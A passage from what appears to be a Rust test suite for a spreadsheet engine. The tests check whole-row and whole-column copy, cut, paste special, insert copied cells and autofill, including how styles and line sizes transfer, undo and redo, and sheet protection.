    let (bold, italic) = whole_column_style_fixture(&mut s, 1);
    s.execute("edit.copy", json!({"sheet": "Sheet1", "range": "C:C"})).unwrap();
    s.execute("selection.set", json!({"range": "H:H"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    let wb = &s.doc().unwrap().wb;
    assert_blank_column_style(wb.sheet(1).unwrap(), 7, &[0, 7, 39], bold);
    assert_blank_column_style(wb.sheet(0).unwrap(), 2, &[0, 7, 39], bold);
    s.execute("edit.undo", json!({})).unwrap();
    assert_blank_column_style(s.doc().unwrap().wb.sheet(1).unwrap(), 7, &[0, 7, 39], italic);
}

fn check_whole_column_cut_style(cross_sheet: bool) {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "C1", "input": "move me"})).unwrap();
    if cross_sheet {
        s.execute("home.insertSheet", json!({"name": "Destination"})).unwrap();
    }
    let target = usize::from(cross_sheet);
    let (bold, _) = whole_column_style_fixture(&mut s, target);
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    wb.sheet_mut(0).unwrap().set_style(CellRef::new(0, 2), bold);
    s.execute("edit.cut", json!({"sheet": "Sheet1", "range": "C:D"})).unwrap();
    s.execute("edit.paste", json!({"at": "H1"})).unwrap();
    assert_eq!(v(&s, "H1"), Value::from("move me"));
    let wb = &s.doc().unwrap().wb;
    assert_blank_column_style(wb.sheet(0).unwrap(), 2, &[0, 39], Default::default());
    assert_blank_column_style(wb.sheet(target).unwrap(), 7, &[39], bold);
}

#[test]
fn whole_column_cut_moves_inherited_style_on_same_sheet() {
    check_whole_column_cut_style(false);
}

#[test]
fn whole_column_cut_moves_inherited_style_to_another_sheet() {
    check_whole_column_cut_style(true);
}

#[test]
fn whole_column_copy_from_unstyled_source_resets_inherited_style() {
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Destination"})).unwrap();
    let (_, italic) = whole_column_style_fixture(&mut s, 1);
    s.execute("cell.set", json!({"cell": "H1", "input": "replace me"})).unwrap();
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    wb.sheet_mut(1).unwrap().set_style(CellRef::new(0, 7), italic);
    s.execute("edit.copy", json!({"sheet": "Sheet1", "range": "F:F"})).unwrap();
    s.execute("selection.set", json!({"range": "H:H"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    assert_blank_column_style(s.doc().unwrap().wb.sheet(1).unwrap(), 7, &[0, 39], Default::default());
}

/// Copy must transfer the style's contents, not its source workbook's style ID.
#[test]
fn whole_column_copy_maps_inherited_style_into_another_workbook() {
    use gridcraft_model::{LineInfo, Style};

    let mut s = s();
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    let mut bold = Style::default();
    bold.font.bold = true;
    let source_id = wb.styles.intern(bold.clone());
    wb.sheet_mut(0).unwrap().cols.insert(2, LineInfo { style: Some(source_id), ..Default::default() });
    s.execute("edit.copy", json!({"range": "C:C"})).unwrap();
    s.execute("file.new", json!({})).unwrap();
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    let mut strike = Style::default();
    strike.font.strike = true;
    wb.styles.intern(strike);
    assert_ne!(wb.styles.get(source_id), &bold, "a raw ID must not resolve to the expected style");
    s.execute("edit.paste", json!({"at": "H1"})).unwrap();
    let wb = &s.doc().unwrap().wb;
    let sh = wb.sheet(0).unwrap();
    let cell = CellRef::new(39, 7);
    assert!(sh.cell(cell).is_none());
    assert_eq!(wb.styles.get(sh.style_id(cell)), &bold, "H40 must inherit the mapped style");
}

/// Overlapping same-sheet cut: the source is reset before the destination takes the lines as
/// they were, so the shared column ends up with the moved style, and undo/redo restore the styles.
#[test]
fn whole_column_cut_onto_an_overlapping_column_moves_inherited_styles() {
    use gridcraft_model::LineInfo;

    let mut s = s();
    let (bold, italic) = whole_column_style_fixture(&mut s, 0);
    let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    sh.cols.remove(&7);
    sh.cols.insert(3, LineInfo { style: Some(italic), ..Default::default() });
    let styles = |s: &Session| {
        let sh = s.doc().unwrap().wb.sheet(0).unwrap();
        assert!(sh.cells.is_empty(), "whole-column cut must not store blank cells");
        [2, 3, 4].map(|col| sh.style_id(CellRef::new(39, col)))
    };
    let normal = Default::default();
    s.execute("edit.cut", json!({"range": "C:D"})).unwrap();
    s.execute("edit.paste", json!({"at": "D1"})).unwrap();
    assert_eq!(styles(&s), [normal, bold, italic]);
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(styles(&s), [bold, italic, normal]);
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!(styles(&s), [normal, bold, italic]);
}

fn whole_column_style_fixture(s: &mut Session, target: usize) -> (gridcraft_model::StyleId, gridcraft_model::StyleId) {
    use gridcraft_model::{LineInfo, Style};

    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    let mut bold = Style::default();
    bold.font.bold = true;
    let bold = wb.styles.intern(bold);
    let mut italic = Style::default();
    italic.font.italic = true;
    let italic = wb.styles.intern(italic);
    wb.sheet_mut(0).unwrap().cols.insert(2, LineInfo { style: Some(bold), ..Default::default() });
    wb.sheet_mut(target).unwrap().cols.insert(7, LineInfo { style: Some(italic), ..Default::default() });
    (bold, italic)
}

fn assert_blank_column_style(sh: &gridcraft_model::Sheet, col: u32, rows: &[u32], expected: gridcraft_model::StyleId) {
    for &row in rows {
        let cell = CellRef::new(row, col);
        assert!(sh.cell(cell).is_none(), "{} must be unstored", cell.a1());
        assert_eq!(sh.style_id(cell), expected, "{} must inherit its column style", cell.a1());
    }
}

#[test]
fn ordinary_range_paste_keeps_destination_line_sizes() {
    use gridcraft_model::LineInfo;

    let mut s = s();
    s.execute("cell.set", json!({"cell": "C3", "input": "source"})).unwrap();
    let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    sh.rows.insert(2, LineInfo { size: Some(44.), custom: true, ..Default::default() });
    sh.rows.insert(7, LineInfo { size: Some(80.), custom: true, ..Default::default() });
    sh.cols.insert(2, LineInfo { size: Some(123.), ..Default::default() });
    sh.cols.insert(7, LineInfo { size: Some(234.), ..Default::default() });
    s.execute("edit.copy", json!({"range": "C3:D4"})).unwrap();
    s.execute("edit.paste", json!({"at": "H8"})).unwrap();
    assert_eq!(v(&s, "H8"), Value::from("source"));
    let sh = s.doc().unwrap().wb.sheet(0).unwrap();
    assert_eq!(sh.row_height(7), 80.);
    assert_eq!(sh.col_width(7), 234.);
}

#[test]
fn whole_line_paste_resets_custom_geometry_when_source_is_absent() {
    use gridcraft_model::LineInfo;

    for (is_row, from, to, old_cell) in [(true, "6:6", "8:8", "A8"), (false, "F:F", "H:H", "H1")] {
        let mut s = s();
        s.execute("cell.set", json!({"cell": old_cell, "input": "replace me"})).unwrap();
        let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
        let lines = if is_row { &mut sh.rows } else { &mut sh.cols };
        lines.insert(7, LineInfo { size: Some(100.), custom: true, ..Default::default() });
        s.execute("edit.copy", json!({"range": from})).unwrap();
        s.execute("selection.set", json!({"range": to})).unwrap();
        s.execute("edit.paste", json!({})).unwrap();
        assert_eq!(v(&s, old_cell), Value::Empty);
        let sh = s.doc().unwrap().wb.sheet(0).unwrap();
        let (actual, default) = if is_row { (sh.row_height(7), sh.default_row_height) } else { (sh.col_width(7), sh.default_col_width) };
        assert_eq!(actual, default, "{from} over {to}");
    }
}

#[test]
fn whole_line_cut_paste_restores_source_defaults() {
    use gridcraft_model::LineInfo;

    for (is_row, from, old_cell, new_cell) in [(true, "3:4", "A3", "A8"), (false, "C:D", "C1", "H1")] {
        for cross_sheet in [false, true] {
            let mut s = s();
            s.execute("cell.set", json!({"cell": old_cell, "input": "move me"})).unwrap();
            if cross_sheet {
                s.execute("home.insertSheet", json!({"name": "Destination"})).unwrap();
            }
            let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
            let lines = if is_row { &mut sh.rows } else { &mut sh.cols };
            for idx in [2, 3] {
                lines.insert(idx, LineInfo { size: Some(100.), hidden: true, custom: true, ..Default::default() });
            }
            s.execute("edit.cut", json!({"range": from, "sheet": "Sheet1"})).unwrap();
            s.execute("sheet.activate", json!({"sheet": if cross_sheet { "Destination" } else { "Sheet1" }})).unwrap();
            s.execute("edit.paste", json!({"at": new_cell})).unwrap();
            assert_eq!(v(&s, new_cell), Value::from("move me"));
            let wb = &s.doc().unwrap().wb;
            let src = wb.sheet(0).unwrap();
            let dest = wb.active().unwrap();
            assert_eq!(src.value(CellRef::parse(old_cell).unwrap()), Value::Empty);
            let size = |sh: &gridcraft_model::Sheet, i| if is_row { sh.row_height(i) } else { sh.col_width(i) };
            let default = if is_row { src.default_row_height } else { src.default_col_width };
            assert_eq!([size(src, 2), size(src, 3)], [default, default], "{from}: cross_sheet={cross_sheet}");
            assert_eq!([size(dest, 7), size(dest, 8)], [0., 0.]);
        }
    }
}

/// Synthetic input for the X32 clipboard cases. Heights are stored in pixels; hidden flags
/// and outline levels here come from the input fixture, not the Excel action's readbacks.
fn whole_row_clipboard_fixture(s: &mut Session) {
    use gridcraft_model::{Color, Fill, LineInfo, Style};

    for (cell, input) in [("A3", "S-A3"), ("A4", "S-A4"), ("A5", "S-A5 summary"), ("A8", "D-A8"), ("A9", "D-A9")] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
    }
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    let mut style = |rgb, bold, italic| {
        let mut st = Style { fill: Fill::solid(Color::Rgb(rgb)), ..Default::default() };
        st.font.bold = bold;
        st.font.italic = italic;
        wb.styles.intern(st)
    };
    let (red, blue, green, yellow) =
        (style(0xFF0000, true, false), style(0x0000FF, true, false), style(0x00B050, false, false), style(0xFFFF00, false, true));
    let sh = wb.sheet_mut(0).unwrap();
    for (row, points, style, hidden, outline) in
        [(2, 30., Some(red), true, 0), (3, 38., None, true, 1), (7, 12., Some(green), false, 2), (8, 45., Some(yellow), true, 0)]
    {
        sh.rows.insert(row, LineInfo { size: Some(points * 4. / 3.), custom: true, style, hidden, outline, ..Default::default() });
        if let Some(style) = style {
            sh.set_style(CellRef::new(row, 0), style);
        }
    }
    sh.cols.insert(2, LineInfo { style: Some(blue), hidden: true, ..Default::default() });
}

fn check_whole_row_clipboard_all(insert: bool) {
    let mut s = s();
    whole_row_clipboard_fixture(&mut s);
    let before = s.doc().unwrap().wb.active().unwrap().rows.clone();
    let check_values = |s: &Session, dest: [Option<&str>; 4]| {
        for (cell, expected) in
            ["A3", "A4", "A5", "A8", "A9", "A10", "A11"].into_iter().zip([Some("S-A3"), Some("S-A4"), Some("S-A5 summary")].into_iter().chain(dest))
        {
            assert_eq!(v(s, cell), expected.map(Value::from).unwrap_or(Value::Empty), "{cell}");
        }
    };
    let applied = |s: &Session| {
        let shifted = if insert { [Some("D-A8"), Some("D-A9")] } else { [None, None] };
        check_values(s, [Some("S-A3"), Some("S-A4"), shifted[0], shifted[1]]);
        let wb = &s.doc().unwrap().wb;
        let sh = wb.active().unwrap();
        assert_eq!([sh.row_height(7), sh.row_height(8)], [0., 0.]);
        for (source, target) in [(2, 7), (3, 8)] {
            // As with ordinary Paste, size, visibility, style and outline level transfer (X44).
            assert_eq!(sh.rows[&target], before[&source]);
        }
        if insert {
            assert_eq!([sh.row_height(9), sh.row_height(10)], [16., 0.]);
            assert_eq!([sh.rows[&9], sh.rows[&10]], [before[&7], before[&8]]);
        } else {
            // x25-paste-special-all-rows: row 10 reads ShowDetail false after the hidden group.
            assert_eq!(sh.rows.get(&9).copied(), Some(gridcraft_model::LineInfo { collapsed: true, ..Default::default() }));
            // Inferred from Excel's whole-column C Bold readback, not individual samples.
            for row in [7, 8] {
                let cell = CellRef::new(row, 2);
                assert!(sh.cell(cell).is_none(), "{} should inherit its style", cell.a1());
                assert!(wb.styles.get(sh.style_id(cell)).font.bold, "{} should be bold", cell.a1());
            }
        }
    };
    s.execute("edit.copy", json!({"range": "3:4"})).unwrap();
    if insert {
        s.execute("home.insertCopiedCells", json!({"at": "A8", "shift": "down"})).unwrap();
    } else {
        s.execute("edit.pasteSpecial", json!({"what": "all", "at": "A8"})).unwrap();
    }
    applied(&s);
    s.execute("edit.undo", json!({})).unwrap();
    check_values(&s, [Some("D-A8"), Some("D-A9"), None, None]);
    assert_eq!(s.doc().unwrap().wb.active().unwrap().rows, before);
    s.execute("edit.redo", json!({})).unwrap();
    applied(&s);
}

#[test]
fn x32_paste_special_all_carries_whole_row_formatting() {
    check_whole_row_clipboard_all(false);
}

#[test]
fn x32_insert_copied_cells_carries_whole_row_formatting() {
    check_whole_row_clipboard_all(true);
}

#[test]
fn x32_paste_special_partial_and_non_all_modes_keep_line_formatting() {
    for (range, what) in [("A3:A4", "all"), ("3:4", "values"), ("3:4", "formulas"), ("3:4", "formats"), ("3:4", "allExceptBorders")] {
        let mut s = s();
        whole_row_clipboard_fixture(&mut s);
        let before = s.doc().unwrap().wb.active().unwrap().rows.clone();
        s.execute("edit.copy", json!({"range": range})).unwrap();
        s.execute("edit.pasteSpecial", json!({"what": what, "at": "A8"})).unwrap();
        assert_eq!(v(&s, "A8"), Value::from(if what == "formats" { "D-A8" } else { "S-A3" }));
        assert_eq!(s.doc().unwrap().wb.active().unwrap().rows, before, "{range}, {what}");
    }
    // Paste All with a modifier stays a cell-only paste too.
    for modifier in [json!({"skipBlanks": true}), json!({"operation": "add"}), json!({"link": true})] {
        let mut s = s();
        whole_row_clipboard_fixture(&mut s);
        let before = s.doc().unwrap().wb.active().unwrap().rows.clone();
        s.execute("edit.copy", json!({"range": "3:4"})).unwrap();
        let mut params = json!({"what": "all", "at": "A8"});
        params.as_object_mut().unwrap().extend(modifier.as_object().unwrap().clone());
        s.execute("edit.pasteSpecial", params).unwrap();
        assert_eq!(s.doc().unwrap().wb.active().unwrap().rows, before, "{modifier}");
    }
}

#[test]
fn x32_whole_row_special_paste_and_insert_obey_protection() {
    use gridcraft_model::{LineInfo, SheetProtection};

    for (command, params) in [("edit.pasteSpecial", json!({"at": "A8", "what": "all"})), ("home.insertCopiedCells", json!({"at": "A8"}))] {
        let mut s = s();
        let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
        sh.rows.insert(2, LineInfo { size: Some(40.), custom: true, ..Default::default() });
        // Leave an existing redo entry: refusal during the insert's paste must not clear it.
        s.execute("cell.set", json!({"cell": "A8", "input": "redo me"})).unwrap();
        s.execute("edit.undo", json!({})).unwrap();
        let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
        sh.protection = Some(SheetProtection { insert_rows: true, ..Default::default() });
        s.execute("edit.copy", json!({"range": "3:3"})).unwrap();
        assert_line_edit_refused(&mut s, command, params, "Formatting rows");
        assert!(s.clipboard.is_some(), "the copy must remain pending");
    }
}

/// Insert Copied and Insert Cut Cells move each line's size with its cells, whichever side of
/// the insertion point the source lies on, for rows and columns. Line `i` holds `Li` and, when
/// `i` is even, a custom size of `100 + i`; every line keeps that pairing after the insert.
#[test]
fn x32_insert_copied_and_cut_lines_follow_their_cells() {
    use gridcraft_model::LineInfo;

    let line = |rows: bool, i: u32| if rows { CellRef::new(i, 0) } else { CellRef::new(0, i) };
    let dump = |s: &Session, rows: bool| -> Vec<(Value, Option<f32>)> {
        let sh = s.doc().unwrap().wb.active().unwrap();
        let lines = if rows { &sh.rows } else { &sh.cols };
        (0..12).map(|i| (sh.value(line(rows, i)), lines.get(&i).and_then(|l| l.size))).collect()
    };
    // (cut, source lines, first line of the insertion point, the labels expected in lines 0..12)
    let cases = [
        (false, (7, 8), 2, [0, 1, 7, 8, 2, 3, 4, 5, 6, 7, 8, 9]),
        (false, (2, 3), 3, [0, 1, 2, 2, 3, 3, 4, 5, 6, 7, 8, 9]),
        (false, (2, 3), 7, [0, 1, 2, 3, 4, 5, 6, 2, 3, 7, 8, 9]),
        (true, (7, 7), 2, [0, 1, 7, 2, 3, 4, 5, 6, 8, 9, -1, -1]),
        (true, (2, 2), 7, [0, 1, 3, 4, 5, 6, 2, 7, 8, 9, -1, -1]),
        // Inserting at the cut lines themselves, or just after them, leaves them in place.
        (true, (2, 3), 2, [0, 1, 2, 3, 4, 5, 6, 7, 8, 9, -1, -1]),
        (true, (2, 3), 4, [0, 1, 2, 3, 4, 5, 6, 7, 8, 9, -1, -1]),
    ];
    for rows in [true, false] {
        for (cut, (first, last), at, labels) in cases {
            let mut s = s();
            let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
            for i in 0..10 {
                sh.set_cell(line(rows, i), gridcraft_model::Cell { value: Value::from(format!("L{i}")), ..Default::default() });
                if i % 2 == 0 {
                    let lines = if rows { &mut sh.rows } else { &mut sh.cols };
                    lines.insert(i, LineInfo { size: Some(100. + i as f32), custom: true, ..Default::default() });
                }
            }
            let source = if rows { gridcraft_core::RangeRef::rows(first, last) } else { gridcraft_core::RangeRef::cols(first, last) };
            s.execute(if cut { "edit.cut" } else { "edit.copy" }, json!({"range": source.a1()})).unwrap();
            let before = dump(&s, rows);
            s.execute("home.insertCopiedCells", json!({"at": line(rows, at).a1()})).unwrap();
            let expected: Vec<(Value, Option<f32>)> = labels
                .iter()
                .map(|&k| match u32::try_from(k) {
                    Ok(k) => (Value::from(format!("L{k}")), (k % 2 == 0).then_some(100. + k as f32)),
                    Err(_) => (Value::Empty, None),
                })
                .collect();
            assert_eq!(dump(&s, rows), expected, "rows {rows}, cut {cut}, {}, at {at}", source.a1());
            s.execute("edit.undo", json!({})).unwrap();
            assert_eq!(dump(&s, rows), before, "undo: rows {rows}, cut {cut}, {}, at {at}", source.a1());
            s.execute("edit.redo", json!({})).unwrap();
            assert_eq!(dump(&s, rows), expected, "redo: rows {rows}, cut {cut}, {}, at {at}", source.a1());
        }
    }
}

/// A Cut stays pending across edits and moves its cells as they are when pasted. The lines it
/// moves are read then too, so a height set after the Cut moves with the row, also when the
/// destination overlaps the source.
#[test]
fn whole_row_cut_moves_line_sizes_as_they_are_when_pasted() {
    use gridcraft_model::LineInfo;

    for (at, first, expected_height) in [("A2", 1, [Some(50.), Some(100.), None]), ("A4", 2, [None, Some(50.), Some(100.)])] {
        let mut s = s();
        s.execute("cell.set", json!({"cell": "A3", "input": "move me"})).unwrap();
        let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
        for row in [2, 3] {
            sh.rows.insert(row, LineInfo { size: Some(100.), custom: true, ..Default::default() });
        }
        let default = sh.default_row_height;
        let heights = |s: &Session| {
            let sh = s.doc().unwrap().wb.sheet(0).unwrap();
            [first, first + 1, first + 2].map(|r| sh.row_height(r))
        };
        s.execute("edit.cut", json!({"range": "3:4"})).unwrap();
        s.execute("home.rowHeight", json!({"rows": "3:3", "height": 50})).unwrap();
        let before = heights(&s);
        s.execute("edit.paste", json!({"at": at})).unwrap();
        assert_eq!(v(&s, at), Value::from("move me"));
        assert_eq!(heights(&s), expected_height.map(|h| h.unwrap_or(default)), "pasting at {at}");
        s.execute("edit.undo", json!({})).unwrap();
        assert_eq!(v(&s, "A3"), Value::from("move me"));
        assert_eq!(heights(&s), before);
    }
}

#[test]
fn whole_row_cut_paste_refuses_a_replaced_source_index() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A3", "input": "source"})).unwrap();
    s.execute("edit.cut", json!({"range": "3:3"})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Other", "before": 0})).unwrap();
    s.execute("cell.set", json!({"cell": "A3", "input": "keep me"})).unwrap();
    s.execute("home.rowHeight", json!({"rows": "3:3", "height": 50})).unwrap();

    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    let mut style = gridcraft_model::Style::default();
    style.protection.locked = false;
    let unlocked = wb.styles.intern(style);
    let sh = wb.sheet_mut(wb.active_sheet()).unwrap();
    sh.rows.get_mut(&2).unwrap().style = Some(unlocked);
    sh.protection = Some(gridcraft_model::SheetProtection { format_rows: true, ..Default::default() });
    assert_line_edit_refused(&mut s, "edit.paste", json!({"at": "A8"}), "source sheet for this cut has moved or been deleted");
    assert_eq!(v(&s, "A3"), Value::from("keep me"));
    assert_eq!(v(&s, "A8"), Value::Empty);
    let wb = &s.doc().unwrap().wb;
    assert_eq!(wb.active().unwrap().row_height(2), 50.);
    assert_eq!(wb.sheet(1).unwrap().value(CellRef::parse("A3").unwrap()), Value::from("source"));
}

/// The cell values of A3 and A8 on each sheet, by name.
fn cut_cells(s: &Session) -> Vec<(String, Value, Value)> {
    let wb = &s.doc().unwrap().wb;
    let at = |sh: &gridcraft_model::Sheet, a: &str| sh.value(CellRef::parse(a).unwrap());
    wb.sheets.iter().map(|sh| (sh.name.clone(), at(sh, "A3"), at(sh, "A8"))).collect()
}

/// A pending Cut finds its source sheet by index. Inserting, deleting or moving a sheet can put
/// another sheet at that index; Paste then refuses instead of moving that sheet's cells.
fn cell_cut_paste_refuses_after(change: &str) {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A3", "input": "source"})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Other"})).unwrap();
    s.execute("cell.set", json!({"sheet": "Other", "cell": "A3", "input": "keep me"})).unwrap();
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    s.execute("edit.cut", json!({"range": "A3"})).unwrap();
    match change {
        "insert" => {
            s.execute("home.insertSheet", json!({"name": "New", "before": 0})).unwrap();
            s.execute("cell.set", json!({"cell": "A3", "input": "keep me too"})).unwrap();
        }
        "delete" => {
            s.execute("home.deleteSheet", json!({"sheet": "Sheet1"})).unwrap();
        }
        _ => {
            s.execute("sheet.move", json!({"sheet": "Sheet1", "to": 1})).unwrap();
        }
    }
    let first = if change == "insert" { "New" } else { "Other" };
    assert_eq!(s.doc().unwrap().wb.sheets[0].name, first);
    s.execute("sheet.activate", json!({"sheet": first})).unwrap();
    let before = cut_cells(&s);
    let refused = s.execute("edit.paste", json!({"at": "A8"}));
    assert!(refused.unwrap_err().to_string().contains("Cut it again"));
    assert_eq!(cut_cells(&s), before);
    assert!(s.clipboard.as_ref().is_some_and(|c| c.cut));
}

#[test]
fn cell_cut_paste_refuses_after_a_sheet_is_inserted_before_the_source() {
    cell_cut_paste_refuses_after("insert");
}

#[test]
fn cell_cut_paste_refuses_after_the_source_sheet_is_deleted() {
    cell_cut_paste_refuses_after("delete");
}

#[test]
fn cell_cut_paste_refuses_after_the_source_sheet_is_moved() {
    cell_cut_paste_refuses_after("move");
}

/// Sheets added after the source leave its index alone, so the Cut still moves its cells.
#[test]
fn cell_cut_pastes_after_a_sheet_is_added_behind_the_source() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A3", "input": "source"})).unwrap();
    s.execute("edit.cut", json!({"range": "A3"})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Other"})).unwrap();
    s.execute("edit.paste", json!({"at": "A8"})).unwrap();
    let cells = cut_cells(&s);
    assert_eq!(cells[0], ("Sheet1".into(), Value::Empty, Value::Empty));
    assert_eq!(cells[1], ("Other".into(), Value::Empty, Value::from("source")));
}

#[test]
fn insert_cut_cells_refuses_when_another_sheet_took_the_source_index() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A3", "input": "source"})).unwrap();
    s.execute("edit.cut", json!({"range": "3:3"})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Other", "before": 0})).unwrap();
    s.execute("cell.set", json!({"cell": "A3", "input": "keep me"})).unwrap();
    let before = cut_cells(&s);
    let refused = s.execute("home.insertCopiedCells", json!({"at": "A8"}));
    assert!(refused.unwrap_err().to_string().contains("Cut it again"));
    assert_eq!(cut_cells(&s), before);
    assert!(s.clipboard.as_ref().is_some_and(|c| c.cut));
}

/// Renaming the source sheet keeps its identity: references to the moved cells follow them.
#[test]
fn cell_cut_paste_after_renaming_the_source_moves_references() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A3", "input": "5"})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "=A3*2"})).unwrap();
    s.execute("edit.cut", json!({"range": "A3"})).unwrap();
    s.execute("sheet.rename", json!({"sheet": 0, "name": "Data"})).unwrap();
    s.execute("edit.paste", json!({"at": "A8"})).unwrap();
    assert_eq!(v(&s, "A8"), Value::number(5.));
    assert_eq!(v(&s, "B1"), Value::number(10.));
}

/// Pin GridCraft's existing behavior, not Excel parity: even if a filter leaves just one visible
/// run, the packed copy does not replace destination line settings.
#[test]
fn filtered_whole_row_copy_keeps_destination_line_sizes() {
    use gridcraft_model::LineInfo;

    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Val", "Tag"], ["a", "keep"], ["b", "keep"], ["c", "hide"]]})).unwrap();
    s.execute("selection.set", json!({"range": "A1:B1"})).unwrap();
    s.execute("data.filter", json!({})).unwrap();
    assert_eq!(s.execute("data.filterBy", json!({"column": "B", "values": ["keep"]})).unwrap()["hiddenRows"], 1);
    let sh = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap();
    sh.rows.insert(1, LineInfo { size: Some(80.), custom: true, ..Default::default() });
    s.execute("edit.copy", json!({"range": "2:4"})).unwrap();
    s.execute("edit.paste", json!({"at": "A20"})).unwrap();
    assert_eq!([v(&s, "A20"), v(&s, "A21"), v(&s, "A22")], [Value::from("a"), Value::from("b"), Value::Empty]);
    let sh = s.doc().unwrap().wb.sheet(0).unwrap();
    assert_eq!(sh.row_height(19), sh.default_row_height);
}

#[test]
fn whole_row_paste_needs_row_formatting_on_a_protected_sheet() {
    use gridcraft_model::{LineInfo, SheetProtection};

    for format_rows in [false, true] {
        let mut s = s();
        s.execute("home.insertSheet", json!({"name": "Locked"})).unwrap();
        let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
        wb.sheet_mut(0).unwrap().rows.insert(2, LineInfo { size: Some(80.), custom: true, ..Default::default() });
        let locked = wb.sheet_index("Locked").unwrap();
        wb.sheet_mut(locked).unwrap().protection = Some(SheetProtection { format_rows, ..Default::default() });
        s.execute("edit.copy", json!({"sheet": "Sheet1", "range": "3:3"})).unwrap();
        s.execute("sheet.activate", json!({"sheet": "Locked"})).unwrap();
        let pasted = s.execute("edit.paste", json!({"at": "A8"}));
        let sh = s.doc().unwrap().wb.sheet(locked).unwrap();
        if format_rows {
            pasted.unwrap();
            assert_eq!(sh.row_height(7), 80.);
        } else {
            assert!(pasted.unwrap_err().to_string().contains("Formatting rows"));
            assert_eq!(sh.row_height(7), sh.default_row_height);
        }
    }
}

/// Synthetic whole-row AutoFill input: rows 3, 4 and 8 carry a custom height and a row style
/// (red bold, blue bold, green) that their cells share; column A counts and column B doubles it.
fn whole_row_autofill_fixture(s: &mut Session) -> [gridcraft_model::StyleId; 3] {
    use gridcraft_model::{Color, Fill, LineInfo, Style};

    for (row, n) in [(3, 1), (4, 2), (8, 6)] {
        s.execute("cell.set", json!({"cell": format!("A{row}"), "input": n.to_string()})).unwrap();
        s.execute("cell.set", json!({"cell": format!("B{row}"), "input": format!("=A{row}*2")})).unwrap();
    }
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    let mut style = |rgb, bold| {
        let mut st = Style { fill: Fill::solid(Color::Rgb(rgb)), ..Default::default() };
        st.font.bold = bold;
        wb.styles.intern(st)
    };
    let styles = [style(0xFF0000, true), style(0x0000FF, true), style(0x00B050, false)];
    let sh = wb.sheet_mut(0).unwrap();
    for (row, points, style) in [(2, 30., styles[0]), (3, 38., styles[1]), (7, 22., styles[2])] {
        sh.rows.insert(row, LineInfo { size: Some(points * 4. / 3.), custom: true, style: Some(style), ..Default::default() });
        for col in 0..2 {
            sh.set_style(CellRef::new(row, col), style);
        }
    }
    styles
}

/// X31, measured in Excel for Mac 16.115.2 (`Range("3:4").AutoFill Range("3:9")`, default fill;
/// case `x25-autofill-whole-rows`): rows 5 to 9 take the heights 30, 38, 30, 38, 30 pt and the row
/// styles of rows 3:4 in turn, so row 8's green is replaced; the cells continue the series and
/// shift the formula. Undo and redo carry the row formatting with the cells.
#[test]
fn whole_row_autofill_repeats_source_row_formatting_and_undoes_it() {
    let mut s = s();
    let [red, blue, green] = whole_row_autofill_fixture(&mut s);
    let before = s.doc().unwrap().wb.sheet(0).unwrap().rows.clone();
    let filled = |s: &mut Session| {
        for a1 in 5..=9 {
            assert_eq!(s.execute("cell.get", json!({"cell": format!("B{a1}")})).unwrap()["formula"], format!("=A{a1}*2"));
            assert_eq!(v(s, &format!("A{a1}")), Value::Number(f64::from(a1) - 2.));
            assert_eq!(v(s, &format!("B{a1}")), Value::Number(2. * (f64::from(a1) - 2.)));
        }
        let sh = s.doc().unwrap().wb.sheet(0).unwrap();
        for (row, (points, style)) in (4..=8).zip([(30., red), (38., blue), (30., red), (38., blue), (30., red)]) {
            let line = sh.rows.get(&row).copied().unwrap_or_default();
            assert_eq!((line.size, line.custom, line.style, line.hidden), (Some(points * 4. / 3.), true, Some(style), false), "row {}", row + 1);
            // A and B were written by the fill; C has no cell and inherits the row style.
            for col in 0..3 {
                assert_eq!(sh.style_id(CellRef::new(row, col)), style, "row {} col {col}", row + 1);
            }
        }
        let others = |rows: &std::collections::BTreeMap<u32, gridcraft_model::LineInfo>| {
            rows.iter().filter(|(r, _)| !(4..=8).contains(*r)).map(|(r, l)| (*r, *l)).collect::<Vec<_>>()
        };
        assert_eq!(others(&sh.rows), others(&before), "rows 2, 3, 4 and 10 keep their formatting");
    };
